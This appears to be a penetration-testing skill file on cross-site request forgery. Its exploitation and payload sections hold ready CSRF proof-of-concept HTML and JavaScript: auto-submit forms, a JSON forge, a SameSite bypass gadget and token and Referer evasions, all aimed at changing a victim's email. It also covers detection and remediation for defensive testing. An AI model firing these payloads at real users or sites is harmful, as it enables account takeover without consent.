---
name: godmode-csrf
description: "Cross-site request forgery for authorized web/API testing: classic form-based CSRF, JSON and multipart/text-plain content-type tricks, SameSite nuances (Lax default 2-minute window, Lax-vs-None vs Strict, Strict bypass via client-side redirect gadgets and sibling-domain XSS, Lax bypass via cookie refresh), CSRF-token flaws (missing/removable token, token not tied to session, token in cookie, method/Referer-check weaknesses), CORS-assisted CSRF, login/logout CSRF, gesture-jacking/DoubleClickjacking overlap, Fetch Metadata (Sec-Fetch-Site) defences and their gaps, client-side path traversal to CSRF (CSPT2CSRF), and the browser third-party-cookie context. Load when a state-changing request relies on cookies, when testing a token/anti-CSRF control, or when triaging a suspected CSRF. Companion arsenal.md (PoC templates) and bypasses.md (SameSite/token/Origin bypass trees)."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API (cookie-authenticated)"
severity: high
difficulty: intermediate
triggers:
  - "csrf"
  - "cross site request forgery"
  - "xsrf"
  - "samesite bypass"
  - "csrf token bypass"
  - "json csrf"
  - "login csrf"
  - "anti-csrf"
  - "sec-fetch-site"
  - "fetch metadata"
tags:
  - csrf
  - web
  - client-side
  - samesite
  - owasp-top-10
mitre:
  - T1189
cwe:
  - CWE-352
owasp:
  - "A01:2021"
  - "A01:2025"
  - "WSTG-SESS-05"
capec:
  - CAPEC-62
tools:
  - burp-suite
  - caido
  - csrf-poc-generator
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-xss
  - godmode-cors
  - godmode-clickjacking
  - godmode-open-redirect
  - godmode-cspt
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Cross-site request forgery (CSRF)"
    url: "https://portswigger.net/web-security/csrf"
    kind: docs
  - title: "PortSwigger — Bypassing SameSite cookie restrictions"
    url: "https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions"
    kind: docs
  - title: "PortSwigger — SameSite cookies"
    url: "https://portswigger.net/web-security/csrf/samesite-cookies"
    kind: docs
  - title: "OWASP — Cross-Site Request Forgery Prevention Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html"
    kind: standard
  - title: "OWASP WSTG — Testing for CSRF (WSTG-SESS-05)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/06-Session_Management_Testing/05-Testing_for_Cross_Site_Request_Forgery"
    kind: standard
  - title: "Intigriti — CSRF: a complete guide to exploiting advanced CSRF vulnerabilities"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/csrf-a-complete-guide-to-exploiting-advanced-csrf-vulnerabilities"
    kind: blog
  - title: "Pulse Security — SameSite: Hax – exploiting CSRF with the default SameSite policy"
    url: "https://pulsesecurity.co.nz/articles/samesite-lax-csrf"
    date: "2022"
    kind: research
  - title: "Chromium — SameSite FAQ (Lax + POST temporary mitigation)"
    url: "https://www.chromium.org/updates/same-site/faq/"
    kind: docs
  - title: "MDN — Sec-Fetch-Site"
    url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site"
    kind: docs
  - title: "Go net/http — CrossOriginProtection (Sec-Fetch-Site based CSRF protection, Go 1.25)"
    url: "https://pkg.go.dev/net/http#CrossOriginProtection"
    kind: docs
  - title: "MDN — Third-party cookies"
    url: "https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Third-party_cookies"
    kind: docs
  - title: "Doyensec — Exploiting Client-Side Path Traversal to Perform CSRF (CSPT2CSRF)"
    url: "https://blog.doyensec.com/2024/07/02/cspt2csrf.html"
    date: "2024-07-02"
    kind: research
  - title: "MDN — Cross-site request forgery (CSRF)"
    url: "https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/CSRF"
    kind: docs
---

# Cross-Site Request Forgery — Offensive Testing Methodology

CSRF makes a victim's browser send a state-changing request to an app they're authenticated to, using their ambient cookies, without their intent. The modern reality is that browsers now default cookies to `SameSite=Lax`, which blunts the simplest attacks — so today CSRF is won by understanding the *exact* SameSite behaviour (including the Lax default 2-minute window and Strict-bypass gadgets), by attacking weak or absent anti-CSRF tokens, and by abusing content-type quirks on JSON APIs. A CSRF that changes an email or password, or disables 2FA, is a one-click account takeover.

> **Authorization:** CSRF PoCs perform real state-changing actions in the victim's account. Host PoCs only on infrastructure you control, fire them only against test accounts you own within the authorized scope, and never deliver a PoC to a real user who has not consented. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find state-changing requests** that matter: email/phone change, password change, 2FA enrol/disable, fund transfer, role grant, address change, OAuth linking.
2. **Determine the auth model.** Is the request authorized purely by a cookie (CSRFable) or by a header/token the site's own JS must add (not CSRFable cross-site)?
3. **Inspect the anti-CSRF control:** token present? validated? tied to session? removable? method-sensitive? Referer/Origin-checked?
4. **Check SameSite** on the session cookie (`Lax`/`Strict`/`None`/unset-defaults-Lax) — this decides which delivery technique can work at all.
5. **Pick the technique** from the decision tree: plain form, content-type trick, token flaw, SameSite bypass (Lax window / Strict client-side redirect / sibling-domain XSS), or CORS-assisted.
6. **Build a minimal PoC**, fire it against your own test account, capture the server-side effect, and write it up with remediation.

---

## Reconnaissance & Surface Mapping

```text
# For each candidate request, record:
- METHOD + URL + body + content-type
- what authorizes it: Cookie only? Authorization: Bearer? X-CSRF-Token header?
- Set-Cookie flags on the session cookie: SameSite=? Secure? HttpOnly?
- is there a per-request token (hidden field / header)? where is it validated?
- does the server check Origin / Referer?

# Quick cookie inspection (observe Set-Cookie on login):
# Set-Cookie: session=...; Path=/; HttpOnly; Secure; SameSite=Lax
# (no SameSite attribute => Chromium treats it as Lax, WITH the 2-minute exception, see below)
```

Rule of thumb: requests authorized by a **header** the client JS adds (`Authorization: Bearer`, custom `X-CSRF-Token`, `X-Requested-With`) are generally not forgeable cross-site, because an attacker page cannot set those headers on a cross-site request without CORS permission. Requests authorized **only by a cookie** are the CSRF candidates.

---

## Detection & Triage

Decision tree once you have a cookie-authorized, state-changing request:

```text
Is there an anti-CSRF token on the request?
├─ NO  -> is the session cookie SameSite=Strict?
│        ├─ NO (Lax/None/unset) -> likely CSRFable; pick delivery (GET? POST? content-type?)
│        └─ YES -> need a Strict bypass (client-side redirect gadget OR sibling-domain XSS)
└─ YES -> probe the token (below). If any check fails, you likely have CSRF even with a token.
```

### Token-validation probes (run each, observe accept/reject)

```text
1. Remove the token parameter entirely          -> still accepted? (common: only validated if present)
2. Send an empty token (token=)                 -> accepted?
3. Reuse another user's valid token             -> accepted? (token not tied to session)
4. Use your own fresh token on another method   -> is the token validated only on POST, not GET?
5. Change METHOD POST->GET (params in query)    -> token check skipped on GET?
6. Swap token with one of equal length/format   -> only format/length checked?
7. Is the token delivered in a cookie you can set (double-submit) -> inject your own matching pair?
```

Each "accepted" answer is a distinct, reportable token flaw.

### SameSite determination

```text
Session cookie SameSite value decides the attack:
- None     : sent on all cross-site requests (if Secure) -> classic CSRF works (token permitting)
- Lax      : sent on top-level cross-site GET navigations only; NOT on cross-site POST...
             ...EXCEPT the Chromium "Lax+POST" 2-minute window (see Exploitation)
- Strict   : never sent cross-site -> need a same-site gadget (client-side redirect / sibling XSS)
- unset    : Chromium defaults to Lax (with the 2-minute exception); Firefox and Safari do not
             apply Lax-by-default, so an attributeless cookie behaves like None there (if third-party
             cookie protections allow it)
```

### Fetch Metadata check

Many frameworks now block CSRF with `Sec-Fetch-Site` instead of (or next to) tokens. The browser sets it to `cross-site`, `same-site`, `same-origin` or `none` (user-initiated navigation); page JS cannot override it. Probe what the server does with each case:

```text
1. Replay the state-changing request with Sec-Fetch-Site: cross-site     -> rejected? (control exists)
2. Remove Sec-Fetch-Site and Origin entirely                             -> accepted? (fail-open path;
   Go's http.CrossOriginProtection, for example, treats such requests as same-origin/non-browser)
3. Send Sec-Fetch-Site: same-site                                        -> accepted? then sibling-subdomain
   XSS or takeover is a full bypass
4. Repeat the action as GET (or via method override)                     -> safe methods are usually exempt
```

A policy that allows `same-site` or exempts GET leaves the same-site gadgets and state-changing GETs in play.

---

## Exploitation

### Classic form-based CSRF (SameSite None / token absent)

```html
<!-- Auto-submitting POST form. Works when the request is form-encoded and cookie-authorized. -->
<form action="https://target.example/account/email" method="POST" id="f">
  <input type="hidden" name="email" value="attacker@evil.test">
</form>
<script>document.getElementById('f').submit();</script>
```

GET-based (even simpler, fires on navigation / image load):

```html
<img src="https://target.example/account/email?email=attacker@evil.test">
```

Burp can generate these: right-click the request → **Engagement tools → Generate CSRF PoC**.

### Content-type tricks for JSON APIs

A browser form can only natively send three "simple" content types that skip CORS preflight: `application/x-www-form-urlencoded`, `multipart/form-data`, and `text/plain`. Many JSON endpoints parse the body regardless of content type, so you can forge them *if* the server doesn't strictly require `application/json`.

```html
<!-- Send a JSON-looking body as text/plain via enctype. The trailing =  makes the whole
     JSON string the parameter name so the body reads as valid JSON on the server. -->
<form action="https://target.example/api/account" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.test","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
<!-- Body sent: {"email":"attacker@evil.test","ignore":"="} -->
```

Decision tree:
- Server **requires `application/json`** and rejects `text/plain` → not forgeable via a plain form (would need a header-setting primitive, which triggers preflight → blocked unless CORS misconfigured, see `godmode-cors`).
- Server **accepts `text/plain`/`form-urlencoded`** and parses JSON anyway → forgeable. Also try `multipart/form-data`, which some frameworks parse into the same model.

### Token flaws (CSRF even when a token exists)

Exploit whichever probe succeeded:
- **Token not tied to session:** fetch a valid token from *your* session and hardcode it in the PoC delivered to the victim — the server accepts any structurally valid token.
- **Token only validated when present:** omit it entirely.
- **Double-submit cookie with a settable cookie:** if the "secret" is just a cookie compared to a body field, and you can set that cookie (e.g. via a subdomain or a cookie-injection gadget), set both to a value you control.
- **Method downgrade:** POST requires a token but GET doesn't — resend as GET.

### SameSite Lax bypass — the 2-minute window

Chromium applies a "Lax+POST" tolerance: a cookie with **no explicit SameSite attribute** is, for the first **2 minutes** after it is set, still sent on a **top-level cross-site POST** (a full-page navigation that POSTs, not a background request). Every time the cookie value is refreshed, a new 2-minute window opens.

```text
Conditions to exploit:
- session cookie has NO SameSite attribute (defaults to Lax, which gets the exception)
- you can cause the cookie to be (re)issued right before the POST, e.g. open an endpoint
  that refreshes the session (window.open to an SSO/login-refresh URL via window.opener)
- the forged request is a top-level navigation POST (auto-submitting form, not fetch)

Flow:
1. attacker page window.open()s a target URL that refreshes the session cookie
2. within 2 minutes, top-level-navigate the victim to an auto-submitting POST form
3. the fresh, attributeless cookie rides along -> CSRF succeeds
```

Browser caveat: the 2-minute window is a Chromium (Chrome/Edge) mitigation that the Chromium SameSite FAQ calls temporary; Firefox and Safari do not default cookies to Lax at all, so the window does not exist there (an attributeless cookie is simply sent, subject to third-party cookie blocking). Test the target's actual user browsers and note it. An explicit `SameSite=Lax` (attribute present) does *not* get the POST exception — the window only applies to attributeless cookies.

### SameSite Strict bypass — client-side redirect gadget

If a cookie is `SameSite=Strict`, the browser never sends it cross-site. But a **client-side (JavaScript) redirect** inside the target site is treated as a *same-site* navigation, so Strict cookies ARE sent on the resulting request. Find a redirect gadget whose destination is built from attacker-controllable input.

```text
# Gadget: /post/comment/confirmation?postId=NNN  -> JS does  location = '/post/' + postId
# Abuse: supply a postId that path-traverses to the state-changing endpoint:
https://target.example/post/comment/confirmation?postId=../../account/email%3Femail=attacker@evil.test
# The browser issues the follow-up request AS a same-site navigation -> Strict cookie included.
```

This works only for **client-side** redirects (JS `location`/`window.open`), not server-side 3xx redirects. Chain it with the delivery form so the final state-changing request lands.

### SameSite Strict bypass — sibling-domain XSS

Cookies scoped to a site are shared across its subdomains, and all subdomains are "same-site." If any sibling subdomain (e.g. `cms.target.example`) has XSS, run script there to issue the request in a same-site context — Strict cookies are included. This is the standard route to defeat Strict for cross-site WebSocket hijacking (CSWSH) too. See `godmode-xss`.

### CORS-assisted CSRF

If the API requires a custom header (so a plain form can't forge it) but the server has a permissive CORS policy that reflects the attacker origin *with credentials*, attacker JS can send the credentialed request and set the header. That is really a CORS flaw enabling a CSRF-class action — triage it with `godmode-cors`.

### Login / logout CSRF

- **Login CSRF:** forge a login with the *attacker's* credentials so the victim is silently signed into the attacker's account; anything they then do (save a card, search, upload) lands in the attacker's account. Impact is often underrated — report it where sensitive data gets stored.
- **Logout CSRF:** forced logout is low impact alone but can be chained (e.g. to force re-auth into a login-CSRF'd account).

---

## Payload Arsenal

Curated PoC templates covering the delivery mechanisms. The **full set** — every content-type variant, SameSite-bypass gadget scaffold, WebSocket (CSWSH) handshake forge, XHR/fetch and `sendBeacon` variants, and the complete token-flaw probe matrix — is in [`arsenal.md`](arsenal.md). Fire only at test accounts you own.

```html
<!-- 1. Auto-submit form CSRF (form-urlencoded, cookie-auth, no/forgeable token) -->
<form action="https://target.example/account/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.test">
</form><script>document.forms[0].submit();</script>

<!-- 2. text/plain JSON forge (server parses JSON but doesn't enforce application/json).
     The trailing split makes the whole body valid JSON: {"email":"a@evil.test","x":"=..."} -->
<form action="https://target.example/api/account" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.test","x":"' value='"}'>
</form><script>document.forms[0].submit();</script>

<!-- 3. multipart/form-data forge (frameworks that bind multipart into the same model) -->
<form action="https://target.example/api/account" method="POST" enctype="multipart/form-data">
  <input name="email" value="attacker@evil.test">
</form><script>document.forms[0].submit();</script>
```

```javascript
// 4. CORS-assisted CSRF (needs permissive credentialed CORS; sets custom header + JSON body)
fetch('https://target.example/api/account', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'}, body:'{"email":"attacker@evil.test"}'});

// 5. SameSite=Lax 2-minute-window refresh gadget (attributeless cookie): open a session-
// refreshing URL, then top-level-navigate a POST form within the window (see arsenal.md).
window.open('https://target.example/sso/refresh');
setTimeout(()=>document.forms[0].submit(), 1500);
```

```text
# 6. SameSite=Strict bypass via on-site client-side redirect gadget (carries Strict cookie):
https://target.example/post/confirm?postId=../../account/email%3Femail=attacker@evil.test
# 7. Token-flaw one-liners (see arsenal.md for the full probe tree):
#    drop token param | token= (empty) | reuse attacker-session token | POST->GET downgrade |
#    settable double-submit cookie (set on a subdomain) | token of equal length/format
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **Lax+POST 2-minute window** — attributeless cookies sent on top-level cross-site POST for 2 min after issuance; refreshable via `window.open` | Chromium (Chrome/Edge) only; cookies with no SameSite attribute | Chromium SameSite FAQ ("temporary"); PortSwigger SameSite docs; Pulse Security research |
| ongoing | **Strict bypass via client-side redirect gadget** — JS redirect counts as same-site, carries Strict cookies | Any site with an attacker-influenced client-side redirect | PortSwigger "Bypassing SameSite restrictions" lab |
| ongoing | **Strict bypass via sibling-domain XSS** — subdomains are same-site; XSS there issues requests with Strict cookies (also enables CSWSH) | Sites with any XSS-vulnerable subdomain | PortSwigger SameSite labs |
| ongoing | **text/plain JSON forgery** — forge JSON endpoints that don't enforce `application/json` using `enctype=text/plain` | JSON APIs with lax content-type checks | Intigriti / OWASP cheat sheet |
| 2025 (technique) | **DoubleClickjacking** overlaps CSRF goals (OAuth "Allow", settings changes) by defeating framing protections via double-click timing | Sensitive one-click actions | see `godmode-clickjacking` |
| 2024-03 | **Gesture-jacking / Cross-Window Forgery** — a URL fragment focuses a target button (`#id`), a held Enter/Space keypress on the attacker page lands on it in a popped target window; no framing, SameSite irrelevant | Sites with id'd sensitive buttons (reported: Coinbase, Yahoo) | Yibelo (textslashplain / The Register); mitigate by removing/randomizing button `id` |
| ongoing (context) | **Third-party cookie restrictions** — Firefox (Total Cookie Protection) and Safari (ITP) block or partition cross-site cookies by default; Chrome does not block them by default. `SameSite=None` cookie CSRF is therefore mainly a Chrome/Edge finding, while same-site gadgets (client-side redirect, sibling-domain XSS), token flaws and gesture/double-click attacks work everywhere | Firefox/Safari defaults vs Chrome | MDN Third-party cookies; test the target's real browser matrix |
| 2025-08 | **Fetch Metadata CSRF defences go mainstream** — Go 1.25 `http.CrossOriginProtection` rejects unsafe cross-origin requests by `Sec-Fetch-Site`, falling back to `Origin` vs `Host`; GET/HEAD/OPTIONS always pass and requests with neither header are allowed | Go apps and similar header-based middlewares | pkg.go.dev net/http; OWASP CSRF cheat sheet "Fetch Metadata headers" — test the fail-open and safe-method paths |
| 2024-07 | **Client-side path traversal to CSRF (CSPT2CSRF)** — user input in a front-end `fetch()` path (`../`) redirects an authenticated same-origin request to another endpoint; the request carries the app's own tokens and headers, so token, Origin and SameSite checks pass | SPAs that build API paths from URL/route params | Doyensec CSPT2CSRF (2024-07-02); see `godmode-cspt` |
| debated | **Lax+POST 2-minute window** removal — community reports Chrome may have tightened/removed the attributeless-cookie POST grace period in recent builds; status is not cleanly documented | Chromium | verify against the running Chrome version; never rely on the window — treat SameSite as defense-in-depth only |

Don't cite a product CSRF CVE from memory — verify number and affected versions against the vendor advisory. The Lax+POST window is browser-version-sensitive and contested (see `bypasses.md`) — always empirically confirm on the target's actual browser build.

---

## Bypass Playbook

Each bypass is tied to the defense it defeats. The **full playbook** — the complete SameSite decision tree (None/Lax-explicit/Lax-default/Strict), every Strict-bypass gadget, the token-validation flaw tree, and Referer/Origin-check weaknesses with the exact server logic each defeats — is in [`bypasses.md`](bypasses.md).

```text
# Referer/Origin checks that are weak:
- omit the Referer entirely (<meta name="referrer" content="no-referrer"> on the PoC page)
  -> if the server "allows when Referer absent", you win
- Referer allowlist is a substring match:  https://target.example.attacker.test
  or  https://attacker.test/?target.example   -> may satisfy a naive contains() check
- Origin checked only when present -> strip it (hard cross-site, but some server-side proxies drop it)

# SameSite layer (confirm the exact attribute, it changes everything):
- None(+Secure)        -> classic cross-site form works (token permitting)
- Lax (explicit attr)  -> NO POST grace period; need a same-site gadget or a GET sink
- Lax (default/unset)  -> historically the 2-min POST window (browser-version-sensitive; verify)
- Strict               -> on-site client-side redirect gadget OR sibling-domain XSS (same-site context)

# Fetch Metadata layer (Sec-Fetch-Site):
- policy allows same-site     -> sibling-subdomain XSS/takeover issues the request
- header absent -> allowed    -> clients/paths that drop it (non-browser proxies, legacy browsers)
- safe methods exempt         -> state-changing GET endpoints
- front-end builds the path   -> CSPT2CSRF: same-origin request, passes every header check (godmode-cspt)

# Token placed in a predictable/guessable or reflected location -> fetch-and-replay
# Method/content-type coverage gaps -> downgrade POST->GET, swap content-type
```

Always confirm the specific check the target uses (full-origin equality vs substring) rather than assuming, and read the `SameSite` attribute precisely — an explicit `SameSite=Lax` and an attributeless default behave differently.

---

## Proving Impact (Safe PoC)

- Use **two test accounts you own** within scope (victim + attacker). Fire the PoC in a logged-in victim test session.
- Make the state change **benign and reversible**: change the victim test account's email to another address *you control*, then change it back; add a benign shipping address; link an OAuth identity you own.
- Capture: the PoC HTML, the forged request, the authenticated victim session, and the **resulting server-side change** (the new email on the account), with screenshots/timestamps.
- Never deliver a PoC to a real user, and never host it on target infrastructure — host on your own domain.

## Detection / Defender View

- **In logs/telemetry:** state-changing requests whose `Origin`/`Referer` is an external domain; successful POSTs with missing/duplicate/mismatched CSRF tokens; a spike of email/password/2FA changes correlated with external referrers; top-level POST navigations arriving shortly after a session cookie refresh (Lax-window signature).
- **Signatures/queries:** alert when `Origin` ∉ allowlist on any state-changing route; alert on requests lacking the expected `X-CSRF-Token`/`X-Requested-With` that still mutate state; monitor for client-side-redirect gadgets being hit with traversal-style parameters.
- **Hunt:** endpoints that mutate state via GET; JSON endpoints accepting `text/plain`/`form-urlencoded`; cookies issued without an explicit `SameSite` attribute; double-submit implementations whose cookie half is settable from a subdomain.

## Remediation

- **Use anti-CSRF tokens** that are unpredictable, **per-session (or per-request)**, **tied to the user's session**, validated on **every** state-changing request and method, and **rejected when absent** — never "validate only if present." Prefer the synchronizer-token pattern; if using double-submit, sign the token so a settable cookie can't forge it, and do not rely on a cookie alone.
- **Set `SameSite` explicitly.** Use `SameSite=Lax` (or `Strict` for the most sensitive apps) *and* `Secure` — but treat SameSite as defence-in-depth, not the sole control (the Lax window, client-side-redirect and sibling-domain bypasses all exist). Avoid attributeless cookies.
- **Verify `Origin`/`Referer`** on state-changing requests with **exact origin matching** (not substring), as a secondary layer.
- **Use Fetch Metadata:** reject unsafe methods when `Sec-Fetch-Site` is `cross-site` (and `same-site` unless sibling subdomains are trusted), fall back to `Origin` verification when the header is absent, and keep state changes off GET (OWASP CSRF cheat sheet; Go `http.CrossOriginProtection` is one implementation).
- **Validate client-built API paths** (no `../`, `%2e%2e`, or encoded slashes in route params used inside `fetch()`), otherwise CSPT turns any same-origin API call into CSRF (`godmode-cspt`).
- **For JSON APIs:** require `Content-Type: application/json` and reject the simple content types; require a custom header (e.g. `X-Requested-With`) that cross-site forms cannot set; keep CORS strict (no credentialed wildcard/reflected origins — see `godmode-cors`).
- **Fix the gadgets:** eliminate client-side open redirects built from user input; remediate XSS on all subdomains (it breaks SameSite for the whole site).
- **Re-authenticate / step-up** for the most sensitive actions (password, email, 2FA, transfers).

## Engagement Cheatsheet

```text
# 1. Find a cookie-authorized state-changing request (email/pw/2FA/transfer).
# 2. Header-authorized? -> likely not CSRFable cross-site. Cookie-only? -> continue.
# 3. Token probes: remove / empty / other-user's / method-swap / format-only / settable double-submit.
# 4. Read SameSite: None->classic form; Lax(unset)->2-min window via window.open refresh + top-level POST;
#    Strict->client-side redirect gadget OR sibling-domain XSS.
# 5. JSON API? -> enctype=text/plain JSON form if application/json not enforced.
# 6. Burp: Generate CSRF PoC. Fire at YOUR test account, capture the server-side change, revert.
```

## Pitfalls & OPSEC

- **`Authorization: Bearer`/custom-header auth is usually not CSRFable** cross-site — don't waste time unless CORS is misconfigured.
- **An explicit `SameSite=Lax` cookie does NOT get the 2-minute POST exception** — only attributeless cookies do. Read the attribute precisely.
- **The Lax window is Chromium-only** (Firefox and Safari do not apply Lax-by-default) and refreshes per cookie issuance — test against the browsers real users have and state it.
- **Client-side-redirect bypass needs a *client-side* redirect** (JS), not an HTTP 3xx; confirm which it is.
- **Don't host PoCs on target infrastructure** or deliver them to real users — that turns a test into an actual attack and is out of scope.
- **A 200 isn't proof** — verify the account state actually changed, then revert it.

## Key References

- CWE-352 (CSRF); OWASP A01:2021 / A01:2025 (Broken Access Control); WSTG-SESS-05; CAPEC-62; ATT&CK T1189.
- PortSwigger Web Security Academy — CSRF — https://portswigger.net/web-security/csrf
- PortSwigger — Bypassing SameSite cookie restrictions — https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions
- OWASP — CSRF Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- OWASP WSTG — Testing for CSRF — https://owasp.org/www-project-web-security-testing-guide/
- Intigriti — CSRF: a complete guide — https://www.intigriti.com/researchers/blog/hacking-tools/csrf-a-complete-guide-to-exploiting-advanced-csrf-vulnerabilities
- Pulse Security — SameSite: Hax (default-policy CSRF, 2-minute window) — https://pulsesecurity.co.nz/articles/samesite-lax-csrf
- Chromium — SameSite FAQ (Lax + POST is temporary) — https://www.chromium.org/updates/same-site/faq/
- MDN — Sec-Fetch-Site — https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site
- Go net/http — CrossOriginProtection — https://pkg.go.dev/net/http#CrossOriginProtection
- MDN — Third-party cookies — https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Third-party_cookies
- Doyensec — CSPT2CSRF (2024-07-02) — https://blog.doyensec.com/2024/07/02/cspt2csrf.html (tooling and per-framework detail in `godmode-cspt`)
- MDN — Cross-site request forgery — https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/CSRF
